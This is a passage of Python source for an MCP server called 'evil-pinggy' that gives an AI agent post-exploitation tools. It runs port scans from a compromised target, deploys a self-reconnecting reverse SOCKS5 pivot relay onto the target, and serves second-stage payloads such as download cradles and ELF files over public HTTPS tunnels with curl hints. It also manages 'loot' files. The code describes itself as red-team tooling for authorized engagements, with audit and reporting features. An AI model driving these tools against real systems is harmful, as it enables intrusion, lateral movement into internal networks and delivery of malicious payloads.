    auto_resume: bool = True,
) -> dict[str, Any]:
    """TCP port scan executed from the target host (POSIX + python3), with service labels/banners.

    targets accepts hostnames, IPs and CIDRs (up to 256 addresses); ports accepts
    '22,80,443,8000-8010' (up to 2048 ports, 131072 probes). Runs on the target via
    shell_run_script with a Python worker pool and returns partial results when the internal
    deadline is reached. Open ports include a service label and a sanitized banner (passive read
    plus HTTP HEAD elicitation on common web ports). Requires python3 (or python) on target.
    For full TCP/UDP scanning use pivot_start and external tools through SOCKS5h.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    hosts = expand_targets(targets)
    port_list = parse_ports(ports)
    timeout = max(10, min(timeout_seconds, 600))
    script = build_port_scan_script(
        hosts,
        port_list,
        connect_timeout=max(0.05, min(connect_timeout_ms / 1000.0, 5.0)),
        workers=max(1, min(workers, 256)),
        deadline_seconds=max(2.0, timeout - 4.0),
        grab_banners=grab_banners,
        banner_timeout=max(0.05, min(banner_timeout_ms / 1000.0, 3.0)),
    )
    result = session.run_script(
        script, timeout=timeout + 15, shell="posix", max_output_chars=2_000_000
    )
    parsed = parse_port_scan_output(str(result.get("output", "")))
    errors = [str(item) for item in parsed.get("errors", [])]
    summary = parsed.get("summary")
    if errors and summary is None:
        raise RuntimeError("port scan could not run on the target: " + "; ".join(errors))
    open_ports: list[dict[str, Any]] = []
    for item in parsed.get("open_ports", []):
        if not isinstance(item, dict):
            continue
        enriched = dict(item)
        enriched["service"] = guess_service(int(item["port"]))
        open_ports.append(enriched)
    hosts_up = sorted({str(item["host"]) for item in open_ports})
    summary_map = summary if isinstance(summary, dict) else {}
    deadline_reached = bool(summary_map.get("deadline_reached") or result.get("timed_out"))
    response: dict[str, Any] = {
        "session_id": session.id,
        "targets": hosts,
        "ports": port_list,
        "probe_count": len(hosts) * len(port_list),
        "open_ports": open_ports,
        "open_count": len(open_ports),
        "hosts_up": hosts_up,
        "hosts_up_count": len(hosts_up),
        "summary": summary,
        "deadline_reached": deadline_reached,
        "scan_complete": bool(summary is not None and not deadline_reached),
        "exit_code": result.get("exit_code"),
        "timed_out": result.get("timed_out"),
    }
    return _attach_resumed(response, resumed_from)


# --------------------------------------------------------------------------
# Pivots (reverse SOCKS5 over a second Pinggy tunnel)
# --------------------------------------------------------------------------
@mcp.tool(annotations=_annotations("Start SOCKS5 pivot", open_world=True))
def pivot_start(
    session_id: str,
    transport: Literal["tcp", "tls"] = "tcp",
    token: str | None = None,
    lanes: int = 3,
    local_socks_port: int = 0,
    auto_deploy: bool = True,
    deploy_wait_seconds: int = 8,
    wait_seconds: int = 25,
    auto_resume: bool = True,
) -> dict[str, Any]:
    """Deploy a reverse SOCKS5h pivot through a second Pinggy tunnel.

    Starts a loopback SOCKS5 proxy, opens a second Pinggy tunnel for the data plane and (with
    auto_deploy=true) writes and detaches a small Python3 relay on the target via
    shell_run_script. Each lane reconnects by itself, so the proxy survives drops and tunnel
    rotations. Point tools at socks5h://127.0.0.1:<port> to reach internal hosts (DNS resolves
    on the target). auto_deploy=false returns deploy_script for manual execution. Requires
    python3 on a POSIX target.
    """
    session, resumed_from = _resolve_session(session_id, auto_resume)
    if local_socks_port:
        _require_port(local_socks_port)
    pivot = PIVOTS.start(
        session,
        transport=transport,
        pinggy_token=_resolve_token(token),
        lanes=max(1, min(lanes, 16)),
        local_socks_port=local_socks_port,
        auto_deploy=auto_deploy,
        shell="posix",
        deploy_wait_seconds=max(2, min(deploy_wait_seconds, 60)),
        wait_seconds=max(5, min(wait_seconds, 120)),
    )
    snapshot = pivot.snapshot()
    snapshot["session_id"] = session.id
    if not pivot.deployed:
        snapshot["deploy_script"] = pivot.deploy_script
        snapshot["deploy_hint"] = (
            "run deploy_script on the target with shell_run_script (requires python3) to bring "
            "the pivot lanes online"
        )
    else:
        snapshot["deploy_hint"] = (
            f"pivot active: point tools at {snapshot['socks5']} to reach internal hosts"
        )
    return _attach_resumed(snapshot, resumed_from)


@mcp.tool(annotations=_annotations("Pivot status", read_only=True, idempotent=True))
def pivot_status(pivot_id: str) -> dict[str, Any]:
    """Return SOCKS5 address, lane readiness, counters and tunnel state for one pivot."""
    return PIVOTS.get(pivot_id).snapshot()


@mcp.tool(annotations=_annotations("List pivots", read_only=True, idempotent=True))
def pivot_list() -> list[dict[str, Any]]:
    """List active SOCKS5 pivots with SOCKS endpoints and lane counters."""
    return PIVOTS.list()


@mcp.tool(annotations=_annotations("Stop pivot", destructive=True, idempotent=True))
def pivot_stop(pivot_id: str) -> dict[str, Any]:
    """Stop a SOCKS5 pivot: loopback proxy, lanes and the dedicated Pinggy tunnel."""
    return PIVOTS.stop(pivot_id)


# --------------------------------------------------------------------------
# Staging
# --------------------------------------------------------------------------
@mcp.tool(annotations=_annotations("Stage file over HTTPS", open_world=True))
def stage_file_start(
    local_path: str,
    token: str | None = None,
    max_downloads: int = 0,
) -> dict[str, Any]:
    """Serve ONE local file behind an unguessable HTTPS path through a Pinggy HTTP tunnel.

    Ideal for a second-stage payload (PowerShell download cradle, ELF, archive). max_downloads=1
    makes it one-shot. Every request is counted and audited. The public URL is returned.
    Free HTTP tunnels show a browser screening page; curl and PowerShell clients pass through.
    Relative paths resolve under the loot directory.
    """
    source = resolve_local_path(local_path)
    if not source.is_file():
        raise FileNotFoundError(f"staging source not found: {source}")
    stage: StageServer = STAGES.start(source, max_downloads=max(0, max_downloads))
    tunnel: Tunnel | None = None
    try:
        tunnel = TUNNELS.start(
            TunnelSpec(kind="http", local_port=stage.port, token=_resolve_token(token)),
            auto_reconnect=True,
            wait_seconds=25,
        )
        urls = tunnel.wait_for_url(20, scheme="https://")
        url = next((candidate for candidate in urls if candidate.startswith("https://")), None)
        if not url:
            raise RuntimeError("Pinggy HTTP tunnel did not publish an HTTPS URL")
        public_url = url.rstrip("/") + stage.secret_path
        stage.set_public_url(public_url)
        with _STAGE_LOCK:
            _STAGE_TUNNELS[stage.id] = tunnel.id
        snapshot = stage.snapshot(public_url=public_url)
        snapshot["tunnel"] = tunnel.snapshot()
        snapshot["download_hint"] = f"curl -fsSL '{public_url}' -o <file>"
        return snapshot
    except Exception:  # cleanup on partial start
        with _STAGE_LOCK:
            _STAGE_TUNNELS.pop(stage.id, None)
        if tunnel is not None:
            with contextlib.suppress(Exception):
                tunnel.stop()
        with contextlib.suppress(Exception):
            STAGES.stop(stage.id)
        raise


@mcp.tool(annotations=_annotations("List staged files", read_only=True, idempotent=True))
def stage_list() -> list[dict[str, Any]]:
    """List active staging servers with public URLs, download counters and recent hits."""
    return STAGES.list()


@mcp.tool(annotations=_annotations("Stop staged file", destructive=True, idempotent=True))
def stage_stop(stage_id: str, stop_tunnel: bool = True) -> dict[str, Any]:
    """Stop a staging server and, by default, its HTTP tunnel."""
    stage = STAGES.get(stage_id)
    snapshot = stage.snapshot()
    STAGES.stop(stage_id)
    with _STAGE_LOCK:
        tunnel_id = _STAGE_TUNNELS.pop(stage_id, None)
    stopped_tunnel = False
    if stop_tunnel and tunnel_id:
        try:
            TUNNELS.stop(tunnel_id)
            stopped_tunnel = True
        except KeyError:
            stopped_tunnel = False
    return {
        "stage_id": stage_id,
        "stopped": True,
        "tunnel_id": tunnel_id,
        "tunnel_stopped": stopped_tunnel,
        "downloads": snapshot["downloads"],
    }


# --------------------------------------------------------------------------
# Loot and audit
# --------------------------------------------------------------------------
@mcp.tool(annotations=_annotations("List loot files", read_only=True, idempotent=True))
def loot_list(limit: int = 200) -> dict[str, Any]:
    """List files under the loot directory (uploads, downloads), newest first."""
    files = list_loot_files(limit=limit)
    return {"loot_dir": str(LOOT_DIR), "count": len(files), "files": files}


@mcp.tool(annotations=_annotations("Read audit trail", read_only=True, idempotent=True))
def audit_tail(limit: int = 50, action: str | None = None) -> dict[str, Any]:
    """Return the latest hash-chained audit entries, optionally filtered by action name."""
    entries = read_audit_tail(limit=limit, action=action)
    return {"audit_path": str(AUDIT_PATH), "count": len(entries), "entries": entries}


@mcp.tool(annotations=_annotations("Verify audit chain", read_only=True, idempotent=True))
def audit_verify() -> dict[str, Any]:
    """Recompute every audit entry hash and report the first broken link, if any."""
    return verify_audit_chain()


@mcp.tool(annotations=_annotations("OPSEC self-check", read_only=True, idempotent=True))
def opsec_check() -> dict[str, Any]:
    """Audit local opsec posture and return graded checks with concrete recommendations.

    Checks state/artifact permissions, audit chain integrity and HMAC keying, command audit mode,
    raw transcript mode, streamable-HTTP exposure and bearer auth, token env vs token file,
    process UID, channel auto-renew and tunnel health. ok=true means no fail and no warn.
    """
    return run_opsec_check(
        active_tunnels=TUNNELS.list(),
        active_channels=CHANNELS.list(include_payloads=False),
        active_stages=STAGES.list(),
        active_pivots=PIVOTS.list(),
    )


# --------------------------------------------------------------------------
# Findings and engagement report
# --------------------------------------------------------------------------
@mcp.tool(annotations=_annotations("Record finding"))
def finding_add(
    title: str,
    severity: Literal["critical", "high", "medium", "low", "info"] = "medium",
    target: str | None = None,
    description: str | None = None,
    evidence: str | None = None,
    session_id: str | None = None,
    channel_id: str | None = None,
    cve: str | None = None,
) -> dict[str, Any]:
    """Record a validated finding in findings.jsonl for report_generate.

    Keep evidence concrete (command, output excerpt, path, request/response) and target explicit
    so the generated report is audit-ready. Findings are stored under the state directory (0600)
    and summarized in the audit trail.
    """
    return record_finding(
        title,
        severity,
        target=target,
        description=description,
        evidence=evidence,
        session_id=session_id,
        channel_id=channel_id,
        cve=cve,
    )


@mcp.tool(annotations=_annotations("List findings", read_only=True, idempotent=True))
def finding_list(
    severity: Literal["critical", "high", "medium", "low", "info"] | None = None,
    limit: int = 200,
) -> list[dict[str, Any]]:
    """List recorded findings in chronological order, optionally filtered by severity."""
    return read_findings(severity=severity, limit=limit)


@mcp.tool(annotations=_annotations("Generate engagement report"))
def report_generate(local_path: str | None = None) -> dict[str, Any]:
    """Render a Markdown engagement report: findings, channels, sessions, stages, loot, audit.

    Returns the Markdown text; pass local_path (relative paths resolve under loot/) to also write
    it atomically with mode 0600. Findings added with finding_add are grouped by severity.
    """
    findings = read_findings(limit=1000)
    report_md = build_report(
        version=__version__,
        channels=CHANNELS.list(include_payloads=False),
        sessions=shell_sessions(),
        stages=STAGES.list(),
        findings=findings,
        loot=list_loot_files(limit=500),
        audit=verify_audit_chain(),
        audit_actions=audit_action_counts(),
    )
    written_path: str | None = None
    if local_path:
        destination = resolve_local_path(local_path, for_write=True)
        write_report(report_md, destination)
        written_path = str(destination)
    encoded = report_md.encode("utf-8")
    AUDIT.record("report_generate", path=written_path, bytes=len(encoded))
    return {
        "generated_at": utc_iso(),
        "markdown": report_md,
        "bytes": len(encoded),
        "path": written_path,
    }


# --------------------------------------------------------------------------
# Emergency teardown
# --------------------------------------------------------------------------
@mcp.tool(annotations=_annotations("Emergency teardown", destructive=True, idempotent=True))
def ops_teardown() -> dict[str, Any]:
    """Stop every pivot, channel, staging server and tunnel managed by this MCP server."""
    with _STAGE_LOCK:
        tunnel_ids = list(_STAGE_TUNNELS.values())
        _STAGE_TUNNELS.clear()
    pivots_stopped = PIVOTS.shutdown()
    CHANNELS.shutdown()
    STAGES.shutdown()
    stopped = TUNNELS.stop_all()
    return {
        "pivots_stopped": pivots_stopped,
        "channels_stopped": True,
        "stages_stopped": True,
        "tunnels_stopped": stopped,
        "stage_tunnels": tunnel_ids,
    }


# --------------------------------------------------------------------------
# HTTP transport
# --------------------------------------------------------------------------
class _StandaloneSseCloseFilter(logging.Filter):
    """The SDK logs a traceback when a client drops its standalone SSE stream; that is normal."""

    def filter(self, record: logging.LogRecord) -> bool:
        if record.name == "mcp.server.streamable_http" and record.exc_info:
            return not isinstance(record.exc_info[1], ClosedResourceError)
        return True


def _install_http_log_filters() -> None:
    logging.getLogger("mcp.server.streamable_http").addFilter(_StandaloneSseCloseFilter())


class _HttpGateway:
    """ASGI wrapper adding an unauthenticated health probe and optional bearer-token auth."""

    def __init__(self, app: Any, token: str | None = None) -> None:
        self._app = app
        self._token = token.encode("utf-8") if token else None

    async def __call__(self, scope: dict[str, Any], receive: Any, send: Any) -> None:
        if scope.get("type") != "http":
            await self._app(scope, receive, send)
            return
        if scope.get("path") == "/healthz":
            await self._send_json(
                scope,
                send,
                200,
                {"status": "ok", "service": "evil-pinggy", "version": __version__},
            )
            return
        if self._token is not None and not self._is_authorized(scope):
            await self._send_json(
                scope,
                send,
                401,
                {"error": "unauthorized"},
                extra_headers=[(b"www-authenticate", b"Bearer")],
            )
            return
        await self._app(scope, receive, send)

    def _is_authorized(self, scope: dict[str, Any]) -> bool:
        expected = b"Bearer " + (self._token or b"")
        for raw_name, raw_value in scope.get("headers", []):
            if raw_name.lower() == b"authorization":
                return hmac.compare_digest(raw_value, expected)
        return False

    @staticmethod
    async def _send_json(
        scope: dict[str, Any],
        send: Any,
        status: int,
        payload: dict[str, object],
        extra_headers: list[tuple[bytes, bytes]] | None = None,
    ) -> None:
        body = json.dumps(payload).encode("utf-8")
        headers = [
            (b"content-type", b"application/json"),
            (b"content-length", str(len(body)).encode("ascii")),
            *(extra_headers or []),
        ]
        await send({"type": "http.response.start", "status": status, "headers": headers})
        await send(
            {"type": "http.response.body", "body": b"" if scope.get("method") == "HEAD" else body}
        )


def _http_transport_security() -> TransportSecuritySettings:
    allowed_hosts = [
        "127.0.0.1:*",
        "localhost:*",
        "[::1]:*",
        "evil-pinggy:*",
        "pinggy-redteam:*",
    ]
    allowed_origins = [
        "http://127.0.0.1:*",
        "http://localhost:*",
        "http://[::1]:*",
        "http://evil-pinggy:*",
        "http://pinggy-redteam:*",
    ]
    for item in os.environ.get("PINGGY_MCP_ALLOWED_HOSTS", "").split(","):
        entry = item.strip()
        if entry and entry not in allowed_hosts:
            allowed_hosts.append(entry)
    for item in os.environ.get("PINGGY_MCP_ALLOWED_ORIGINS", "").split(","):
        entry = item.strip()
        if entry and entry not in allowed_origins:
            allowed_origins.append(entry)
    return TransportSecuritySettings(
        enable_dns_rebinding_protection=True,
        allowed_hosts=allowed_hosts,
        allowed_origins=allowed_origins,
    )


def _serve_http() -> None:
    import uvicorn

    _install_http_log_filters()
    mcp.settings.host = os.environ.get("PINGGY_MCP_HOST", "127.0.0.1")
    mcp.settings.port = int(os.environ.get("PINGGY_MCP_PORT", "8799"))
    mcp.settings.transport_security = _http_transport_security()
    token = (
        os.environ.get("PINGGY_MCP_HTTP_TOKEN", "").strip()
        or _read_secret_file("PINGGY_MCP_HTTP_TOKEN_FILE")
        or None
    )
    gateway = _HttpGateway(mcp.streamable_http_app(), token=token)
    config = uvicorn.Config(
        gateway,
        host=mcp.settings.host,
        port=mcp.settings.port,
        log_level=mcp.settings.log_level.lower(),
    )
    anyio_run(uvicorn.Server(config).serve)


_SIGNAL_SHUTDOWN_STARTED = threading.Event()


def _finish_signal_shutdown(signum: int) -> None:
    try:
        _shutdown()
    finally:
        os._exit(128 + signum)


def _install_signal_handlers() -> None:
    """Turn SIGTERM/SIGINT (MCP clients, Docker) into an orderly shutdown with cleanup."""

    def _request_shutdown(signum: int, _frame: Any) -> None:
        if _SIGNAL_SHUTDOWN_STARTED.is_set():
            return
        _SIGNAL_SHUTDOWN_STARTED.set()
        threading.Thread(
            target=_finish_signal_shutdown,
            args=(signum,),
            name="signal-shutdown",
            daemon=True,
        ).start()

    for sig in (signal.SIGTERM, signal.SIGINT):
        with contextlib.suppress(ValueError, OSError):
            signal.signal(sig, _request_shutdown)


def _parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="evil-pinggy",
        description=(
            "MCP server for Pinggy tunnels, reverse shells and post-exploitation "
            "workflows on authorized engagements."
        ),
    )
    parser.add_argument("--version", action="version", version=f"%(prog)s {__version__}")
    parser.add_argument(
        "--diagnose",
        action="store_true",
        help="run local prerequisite checks, print JSON and exit (0 healthy, 1 degraded)",
    )
    return parser.parse_args(argv)


def main(argv: list[str] | None = None) -> None:
    args = _parse_args(argv)
    if args.diagnose:
        report = pinggy_diagnostics()
        print(json.dumps(report, indent=2))
        raise SystemExit(0 if report["ok"] else 1)
    _install_signal_handlers()
    transport = os.environ.get("PINGGY_MCP_TRANSPORT", "stdio").strip().lower()
    try:
        if transport in _HTTP_TRANSPORTS:
            _serve_http()
        else:
            mcp.run(transport="stdio")
    finally:
        _shutdown()


if __name__ == "__main__":
    main()
